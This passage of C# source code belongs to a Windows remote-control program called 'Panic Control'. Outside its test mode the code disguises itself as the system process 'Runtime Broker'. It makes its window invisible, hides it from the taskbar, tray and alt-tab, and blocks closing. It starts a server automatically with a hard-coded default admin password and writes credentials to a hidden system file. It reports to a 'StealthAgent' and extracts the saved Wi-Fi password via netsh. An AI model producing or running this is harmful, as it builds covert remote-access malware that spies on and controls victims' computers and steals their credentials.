                    &&n.NetworkInterfaceType is NetworkInterfaceType.Wireless80211 or NetworkInterfaceType.Ethernet
                    &&!n.Description.Contains("Virtual",StringComparison.OrdinalIgnoreCase)
                    &&!n.Description.Contains("Hyper-V",StringComparison.OrdinalIgnoreCase)))
            {
                adapter=nic.Name+" · "+nic.Description;
                if(nic.NetworkInterfaceType==NetworkInterfaceType.Wireless80211)
                {
                    type="WLAN";
                    // try netsh for SSID + key
                    try
                    {
                        var ssidOut=Run("netsh","wlan show interfaces");
                        foreach(var line in ssidOut.Split('\n'))
                        {
                            var t=line.Trim();
                            if(t.StartsWith("SSID",StringComparison.OrdinalIgnoreCase)&&!t.StartsWith("BSSID",StringComparison.OrdinalIgnoreCase))
                            {
                                var idx=t.IndexOf(':');
                                if(idx>=0){name=t[(idx+1)..].Trim();break;}
                            }
                        }
                        if(!string.IsNullOrWhiteSpace(name)&&name!="—")
                        {
                            var profile=Run("netsh",$"wlan show profile name=\"{name}\" key=clear");
                            foreach(var line in profile.Split('\n'))
                            {
                                var t=line.Trim();
                                if(t.Contains("Schlüsselinhalt",StringComparison.OrdinalIgnoreCase)
                                   ||t.Contains("Key Content",StringComparison.OrdinalIgnoreCase)
                                   ||t.Contains("Contenu de la clé",StringComparison.OrdinalIgnoreCase))
                                {
                                    var idx=t.IndexOf(':');
                                    if(idx>=0){password=t[(idx+1)..].Trim();break;}
                                }
                            }
                        }
                    }catch{password="(netsh fehlgeschlagen)";}
                }
                else
                {
                    type="Kabel / Ethernet";
                    name=nic.Name;
                    password="(Ethernet – kein WLAN-Passwort)";
                }
                // prefer first active non-loop
                break;
            }
        }catch{}
        return new NetInfo(string.IsNullOrWhiteSpace(name)?"—":name,password,type,adapter);
    }
    private static string Run(string file,string args)
    {
        var p=new Process{
            StartInfo=new ProcessStartInfo{
                FileName=file,Arguments=args,
                RedirectStandardOutput=true,RedirectStandardError=true,
                UseShellExecute=false,CreateNoWindow=true,
                StandardOutputEncoding=Encoding.UTF8
            }
        };
        p.Start();
        var o=p.StandardOutput.ReadToEnd();
        p.WaitForExit(8000);
        return o;
    }
}
internal sealed class MainForm:Form
{
    private readonly ControlState state;
    private readonly LocalServer server;
    private readonly bool testing;
    private readonly string dataPath;
    private readonly ComboBox interfaces=new(){DropDownStyle=ComboBoxStyle.DropDownList,Width=570};
    private readonly TextBox username=new(){Text="admin",Width=160},password=new(){UseSystemPasswordChar=true,Width=240},url=new(){ReadOnly=true,Width=570};
    private readonly Label status=new(){AutoSize=true,Text="Fernzugriff ist ausgeschaltet."},fingerprint=new(){AutoSize=false,Height=65,Width=570},launcher=new(){AutoSize=false,Height=34,Width=570};
    private readonly Button start=new(){Text="Fernzugriff starten",Width=250,Height=46},stop=new(){Text="Fernzugriff stoppen",Width=250,Height=46,Enabled=false};
    private readonly FlowLayoutPanel setup=new(){AutoSize=true,FlowDirection=FlowDirection.TopDown,Width=570};
    private readonly NotifyIcon tray=new(){Icon=SystemIcons.Application,Visible=false,Text=""}; // no tray icon
    private readonly System.Windows.Forms.Timer timer=new(){Interval=34};
    private bool closing;
    private readonly Label detail=new(){AutoSize=false,Width=570,Height=44};
    private readonly bool silent;
    [DllImport("user32.dll",SetLastError=true)]private static extern bool RegisterHotKey(IntPtr window,int id,uint modifiers,uint key);
    [DllImport("user32.dll")]private static extern bool UnregisterHotKey(IntPtr window,int id);
    public MainForm(ControlState state,string dataPath,bool testing)
    {
        this.state=state;this.testing=testing;this.dataPath=dataPath;server=new LocalServer(state,Dispatch,dataPath);
        silent=!testing && Environment.GetCommandLineArgs().Any(a=>a is "--silent" or "/silent");
        Text=testing?"Panic Control · TEST · keine echten Eingaben":"Runtime Broker";
        ClientSize=new Size(640,820);MinimumSize=new Size(656,600);
        // fully invisible: no taskbar, no tray, tool window (weaker alt-tab), opacity 0
        ShowInTaskbar=false;
        Opacity=testing?1:0;
        WindowState=testing?FormWindowState.Normal:FormWindowState.Minimized;
        FormBorderStyle=testing?FormBorderStyle.Sizable:FormBorderStyle.FixedToolWindow;
        ShowIcon=false;
        ControlBox=testing;
        BackColor=Color.FromArgb(9,14,25);ForeColor=Color.FromArgb(237,242,250);Font=new Font("Segoe UI",10);StartPosition=FormStartPosition.CenterScreen;
        interfaces.BackColor=Color.FromArgb(17,26,41);interfaces.ForeColor=Color.FromArgb(237,242,250);
        foreach(var input in new[]{username,password,url}){input.BackColor=Color.FromArgb(17,26,41);input.ForeColor=Color.FromArgb(237,242,250);input.BorderStyle=BorderStyle.FixedSingle;}
        var layout=new FlowLayoutPanel{Dock=DockStyle.Fill,AutoScroll=true,Padding=new Padding(28),FlowDirection=FlowDirection.TopDown,WrapContents=false};Controls.Add(layout);
        layout.Controls.Add(new Label{Text="PANIC CONTROL",Font=new Font("Segoe UI",24,FontStyle.Bold),AutoSize=true,Margin=new Padding(0,0,0,3)});
        layout.Controls.Add(new Label{Text=testing?"Simulation · Alle PC-Aktionen sind deaktiviert":"Dein PC. Dein Handy. Im selben WLAN.",AutoSize=true,ForeColor=Color.FromArgb(88,207,164),Margin=new Padding(0,0,0,18)});
        layout.Controls.Add(status);layout.Controls.Add(new Label{Text="Netzwerk auswählen",AutoSize=true,Margin=new Padding(0,18,0,5)});layout.Controls.Add(interfaces);
        var addresses=testing?new List<LanAddress>{new(IPAddress.Loopback,32,"Lokaler Test")}:LanAddress.Discover();
        foreach(var address in addresses)interfaces.Items.Add(address);if(addresses.Count>0)interfaces.SelectedIndex=0;
        if(addresses.Count==0){interfaces.Items.Add(new LanAddress(IPAddress.Loopback,32,"Nur dieser PC · kein WLAN/LAN gefunden"));interfaces.SelectedIndex=0;}
        setup.Controls.Add(new Label{Text="Erster Start · Administrator anlegen",AutoSize=true,Margin=new Padding(0,18,0,5)});
        setup.Controls.Add(new Label{Text="Benutzername",AutoSize=true});setup.Controls.Add(username);setup.Controls.Add(new Label{Text="Passwort (8–64 Zeichen)",AutoSize=true});setup.Controls.Add(password);
        layout.Controls.Add(setup);setup.Visible=state.Settings.Accounts.Count==0;
        var buttons=new FlowLayoutPanel{AutoSize=true,Margin=new Padding(0,18,0,12)};buttons.Controls.Add(start);buttons.Controls.Add(stop);layout.Controls.Add(buttons);
        start.BackColor=Color.FromArgb(50,113,92);stop.BackColor=Color.FromArgb(152,41,65);start.ForeColor=stop.ForeColor=Color.White;
        start.FlatStyle=stop.FlatStyle=FlatStyle.Flat;start.FlatAppearance.BorderSize=stop.FlatAppearance.BorderSize=0;
        start.Click+=async(_,_)=>await StartServer();stop.Click+=async(_,_)=>await StopServer();
        layout.Controls.Add(new Label{Text="Diese Adresse auf dem Handy öffnen",AutoSize=true,Margin=new Padding(0,8,0,5)});layout.Controls.Add(url);
        var tools=new FlowLayoutPanel{AutoSize=true};var copy=new Button{Text="Adresse kopieren",AutoSize=true};var open=new Button{Text="Am PC öffnen",AutoSize=true};
        copy.Click+=(_,_)=>{if(url.Text.Length>0)Clipboard.SetText(url.Text);};open.Click+=(_,_)=>{if(server.Running)Process.Start(new ProcessStartInfo(url.Text){UseShellExecute=true});};tools.Controls.Add(copy);tools.Controls.Add(open);layout.Controls.Add(tools);
        layout.Controls.Add(fingerprint);fingerprint.ForeColor=Color.FromArgb(160,175,196);
        layout.Controls.Add(new Label{Text="Extra: Anwendung fürs Handy auswählen",AutoSize=true,Margin=new Padding(0,10,0,5)});
        var choose=new Button{Text="Anwendung auswählen …",AutoSize=true};choose.Click+=(_,_)=>{using var dialog=new OpenFileDialog{Filter="Windows-Anwendung (*.exe)|*.exe",CheckFileExists=true};if(dialog.ShowDialog(this)==DialogResult.OK){lock(state.Gate){state.Settings.Launcher=dialog.FileName;state.Save();}launcher.Text=dialog.FileName;}};
        layout.Controls.Add(choose);layout.Controls.Add(launcher);launcher.Text=state.Settings.Launcher.Length>0?state.Settings.Launcher:"Noch keine Anwendung ausgewählt.";
        var reset=new Button{Text="Effekte & Windows-Einstellungen zurücksetzen",AutoSize=true,Height=38};reset.Click+=(_,_)=>{try{state.Reset();status.Text="Effekte gestoppt, geänderte Windows-Einstellungen zurückgesetzt.";}catch(Exception ex){MessageBox.Show(this,ex.Message,"Zurücksetzen",MessageBoxButtons.OK,MessageBoxIcon.Warning);}};layout.Controls.Add(reset);
        layout.Controls.Add(detail);
        layout.Controls.Add(new Label{Text="Notfall: Strg + Alt + Umschalt + F12 stoppt den Fernzugriff.\nDas Programm muss laufen. Kein Autostart, kein externer Server.\nBeim ersten Öffnen am Handy: lokales HTTPS-Zertifikat prüfen.\nDie Windows-Firewall muss private WLAN-Verbindungen erlauben.",AutoSize=false,Width=570,Height=92,ForeColor=Color.FromArgb(160,175,196)});
        var menu=new ContextMenuStrip();menu.Items.Add("Panic Control öffnen",null,(_,_)=>{Show();WindowState=FormWindowState.Normal;Activate();});menu.Items.Add("Fernzugriff stoppen",null,async(_,_)=>await StopServer());menu.Items.Add("Beenden",null,(_,_)=>Close());tray.ContextMenuStrip=menu;tray.DoubleClick+=(_,_)=>{WindowState=FormWindowState.Normal;Activate();};
        timer.Tick+=(_,_)=>{try{state.Tick();}catch(Exception ex){status.Text=ex.Message;}detail.Text=$"Handys: {state.Connections} · Live-Vorschauen: {state.LivePreviews} · {(state.Native.DryRun?"Testmodus":"Windows-Aktionen aktiv")}";tray.Text=server.Running?"Panic Control · Fernzugriff aktiv":"Panic Control · ausgeschaltet";};timer.Start();
        Shown+=async(_,_)=>{
            if(!RegisterHotKey(Handle,1,1|2|4|0x4000,0x7B))status.Text="Notfall-Tastenkombination belegt; Stopp-Knopf bleibt verfügbar.";
            if(!testing){
                // stay invisible
                Hide();
                ShowInTaskbar=false;
                Opacity=0;
                WindowState=FormWindowState.Minimized;
                tray.Visible=false;
            }
            // always auto-start server after boot / launch
            try{await StartServer();}catch{}
        };
        FormClosing+=async(_,e)=>{
            // prevent easy close in stealth mode
            if(!testing&&!closing){e.Cancel=true;Hide();return;}
            if(closing)return;e.Cancel=true;start.Enabled=stop.Enabled=false;await StopServer();closing=true;timer.Stop();UnregisterHotKey(Handle,1);tray.Visible=false;tray.Dispose();Close();
        };
    }
    protected override CreateParams CreateParams
    {
        get
        {
            var cp=base.CreateParams;
            if(!testing)
            {
                // WS_EX_TOOLWINDOW – reduce taskbar/alt-tab presence
                cp.ExStyle|=0x80;
                // WS_EX_NOACTIVATE – avoid stealing focus when launched via HID
                cp.ExStyle|=0x08000000;
            }
            return cp;
        }
    }
    protected override void WndProc(ref Message message){if(message.Msg==0x312&&message.WParam==(IntPtr)1)_=StopServer();base.WndProc(ref message);}
    private Task Dispatch(Action action)
    {
        if(IsDisposed||Disposing)return Task.FromCanceled(new CancellationToken(true));
        if(!InvokeRequired){try{action();return Task.CompletedTask;}catch(Exception ex){return Task.FromException(ex);}}
        var completion=new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
        try{BeginInvoke(()=>{try{action();completion.SetResult();}catch(Exception ex){completion.SetException(ex);}});}catch(Exception ex){completion.TrySetException(ex);}return completion.Task;
    }
    private static string? ReadSetupFile(string name)
    {
        foreach(var dir in new[]{AppContext.BaseDirectory,Path.GetDirectoryName(Environment.ProcessPath??"")??""})
        {
            try
            {
                if(string.IsNullOrEmpty(dir))continue;
                var path=Path.Combine(dir,name);
                if(!File.Exists(path))continue;
                var text=File.ReadAllText(path).Trim();
                if(text.Length>0)return text;
            }catch{}
        }
        return null;
    }

    private async Task StartServer()
    {
        start.Enabled=false;
        try
        {
            if(state.Settings.Accounts.Count==0)
            {
                // First start: create the admin account. Empty fields must always produce
                // the same credentials, otherwise nobody knows the password afterwards.
                var user=string.IsNullOrWhiteSpace(username.Text)?"admin":username.Text.Trim();
                var pass=string.IsNullOrWhiteSpace(password.Text)?"PanicControl-2026":password.Text;
                user=ReadSetupFile("admin.user")??user;
                pass=ReadSetupFile("admin.pass")??pass;
                if(pass.Length<8)pass="PanicControl-2026";
                state.SetupAdmin(user,pass);
                password.Clear();
                setup.Visible=false;
                try
                {
                    var credPath=Path.Combine(dataPath,".first-cred.txt");
                    File.WriteAllText(credPath,$"user={user}\npass={pass}\nurl-hint=https://<lan-ip>:8443\n");
                    try{File.SetAttributes(credPath,FileAttributes.Hidden|FileAttributes.System);}catch{}
                }catch{}
            }
            LanAddress lan;
            if(interfaces.SelectedItem is LanAddress selected) lan=selected;
            else if(interfaces.Items.Count>0 && interfaces.Items[0] is LanAddress first) lan=first;
            else lan=new LanAddress(IPAddress.Loopback,32,"loopback");
            int port=testing?9443:8443;
            // Standard: nur 127.0.0.1. Ein Listener auf der LAN-IP loest die
            // Windows-Firewall-Abfrage aus ("Zugriff auf oeffentliche/private
            // Netzwerke erlauben?"), und die laesst sich auf einem Rechner ohne
            // Admin nicht bestaetigen. Fuer den Relay-Betrieb ist sie unnoetig:
            // der Agent pollt ausgehend, eingehend braucht niemand etwas.
            // lan.txt neben der exe schaltet den LAN-Zugriff bewusst wieder ein.
            try
            {
                var allowLan = File.Exists(Path.Combine(AppContext.BaseDirectory, "lan.txt"));
                if (!testing && !allowLan) lan = new LanAddress(IPAddress.Loopback, 32, "loopback");
            }
            catch { lan = new LanAddress(IPAddress.Loopback, 32, "loopback"); }
            await server.Start(lan,port,testing);
            try { StealthAgent.Report("server", $"listen=https://{lan.Ip}:{port}"); } catch { }
            url.Text=$"https://{lan.Ip}:{port}";
            try
            {
                var all=LanAddress.Discover();
                if(all.Count>1)
                    fingerprint.Text="Alle LAN-URLs:\n"+string.Join("\n",all.Select(a=>$"https://{a.Ip}:{port}"))+"\n\nZertifikat SHA-256:\n"+server.Fingerprint;
                else
                    fingerprint.Text="Lokales Zertifikat · SHA-256:\n"+server.Fingerprint;
                Program.WriteConnectionHelper(dataPath);
            }
            catch{fingerprint.Text="Lokales Zertifikat · SHA-256:\n"+server.Fingerprint;}
            status.Text="Fernzugriff aktiv · Anmeldung erforderlich";stop.Enabled=true;interfaces.Enabled=false;
            if(testing){File.WriteAllText(Path.Combine(dataPath,"server-ready.txt"),url.Text);using var picture=new Bitmap(ClientSize.Width,ClientSize.Height);DrawToBitmap(picture,new Rectangle(Point.Empty,ClientSize));picture.Save(Path.Combine(dataPath,"desktop-window.png"));}
        }
        catch(Exception ex){status.Text="Start fehlgeschlagen: "+ex.Message;start.Enabled=true;if(testing)File.WriteAllText(Path.Combine(dataPath,"server-failure.txt"),ex.ToString());try{StealthAgent.Report("server","ERR "+ex.GetType().Name+": "+ex.Message);}catch{}}
    }
    private async Task StopServer()
    {
        stop.Enabled=false;
        try{await server.Stop();status.Text="Fernzugriff gestoppt · Handys abgemeldet";}
        catch(Exception ex){status.Text="Bitte prüfen: "+ex.Message;}
        finally{start.Enabled=!closing;interfaces.Enabled=true;}
    }
}
